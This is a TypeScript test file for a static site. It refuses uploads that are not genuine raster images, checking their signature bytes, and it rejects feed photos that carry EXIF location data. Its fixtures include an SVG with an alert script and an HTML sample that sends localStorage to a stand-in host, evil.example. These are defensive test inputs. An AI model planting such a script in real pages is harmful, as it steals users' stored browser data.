// Run with: npm test (also runs in the deploy workflow, so a bad upload stops the deploy)
//
// static/images/uploads, the images saved next to posts and the photos of My Feed are served from the site's own
// origin. An SVG or HTML file there could run script as the site (read what it keeps in the browser, or pose as its pages),
// so only raster images are allowed, and each file's bytes must match its extension (an SVG renamed .png is caught).
import assert from "node:assert/strict";
import { readdirSync, readFileSync, statSync } from "node:fs";
import { extname, join } from "node:path";
import { test } from "node:test";

const UPLOADS = "static/images/uploads";
const POSTS = "src/content/posts";
const FEED = "src/content/feed";

const startsWith = (bytes: Uint8Array, signature: number[], offset = 0) =>
    signature.every((byte, i) => bytes[offset + i] === byte);
const ascii = (text: string) => [...text].map((c) => c.charCodeAt(0));

/** File signatures, read from the first bytes. */
const MATCHES: Record<string, (bytes: Uint8Array) => boolean> = {
    ".png": (b) => startsWith(b, [0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a]),
    ".jpg": (b) => startsWith(b, [0xff, 0xd8, 0xff]),
    ".jpeg": (b) => startsWith(b, [0xff, 0xd8, 0xff]),
    ".gif": (b) => startsWith(b, ascii("GIF87a")) || startsWith(b, ascii("GIF89a")),
    ".webp": (b) => startsWith(b, ascii("RIFF")) && startsWith(b, ascii("WEBP"), 8),
    ".avif": (b) => startsWith(b, ascii("ftypavi"), 4),
};
const IGNORED = new Set([".gitkeep"]);

const filesIn = (dir: string): string[] => {
    let names: string[];
    try {
        names = readdirSync(dir);
    } catch {
        return []; // no uploads yet
    }
    // Dot entries are local editor state (Obsidian's .obsidian/, .DS_Store) that Git ignores and the build never serves
    return names
        .filter((name) => !name.startsWith("."))
        .flatMap((name) => {
            const path = join(dir, name);
            return statSync(path).isDirectory() ? filesIn(path) : [path];
        });
};

/** Why a file may not sit in the uploads folder, or null. Exported for the unit tests below. */
export const uploadProblem = (path: string, bytes: Uint8Array): string | null => {
    const name = path.split(/[\\/]/).pop()!;
    if (IGNORED.has(name)) return null;
    const ext = extname(name).toLowerCase();
    const matches = MATCHES[ext];
    if (!matches) return `${path}: only ${Object.keys(MATCHES).join(", ")} images may be uploaded`;
    if (!matches(bytes)) return `${path}: content is not a real ${ext.slice(1)} image`;
    return null;
};

/** Next to a post, besides its Markdown, only images may sit. */
const postAssets = () => filesIn(POSTS).filter((path) => extname(path).toLowerCase() !== ".md");

const feedPhotos = () => filesIn(FEED).filter((path) => !path.endsWith("feed.yml"));

/** Phones write where and when a photo was taken into its EXIF block (JPEG "Exif", WebP "EXIF", PNG "eXIf"). */
export const hasExif = (bytes: Uint8Array) => /Exif\0\0|EXIF|eXIf/.test(Buffer.from(bytes).toString("latin1"));

test("every uploaded file is a real raster image", () => {
    const problems = [...filesIn(UPLOADS), ...postAssets(), ...feedPhotos()]
        .map((path) => uploadProblem(path, new Uint8Array(readFileSync(path).subarray(0, 16))))
        .filter(Boolean);
    assert.deepEqual(problems, []);
});

test("no photo of My Feed carries EXIF data, which can hold the place it was taken", () => {
    assert.deepEqual(
        feedPhotos().filter((path) => hasExif(readFileSync(path))),
        [],
    );
    assert.ok(hasExif(new Uint8Array([0xff, 0xd8, 0xff, 0xe1, 0, 0, ...ascii("Exif"), 0, 0])));
});

const PNG = new Uint8Array([0x89, 0x50, 0x4e, 0x47, 0x0d, 0x0a, 0x1a, 0x0a, 0, 0, 0, 0]);
const SVG = new TextEncoder().encode('<svg xmlns="http://www.w3.org/2000/svg"><script>alert(1)</script></svg>');
const HTML = new TextEncoder().encode("<!doctype html><script>fetch('//evil.example?'+localStorage)</script>");

test("an SVG, an HTML page or a script is refused", () => {
    assert.ok(uploadProblem("x/logo.svg", SVG));
    assert.ok(uploadProblem("x/page.html", HTML));
    assert.ok(uploadProblem("x/a.js", HTML));
});

test("an SVG or HTML file renamed to .png is refused", () => {
    assert.ok(uploadProblem("x/logo.png", SVG));
    assert.ok(uploadProblem("x/page.jpg", HTML));
});

test("a real image is accepted", () => {
    assert.equal(uploadProblem("x/chart.png", PNG), null);
    assert.equal(uploadProblem("x/.gitkeep", new Uint8Array()), null);
});
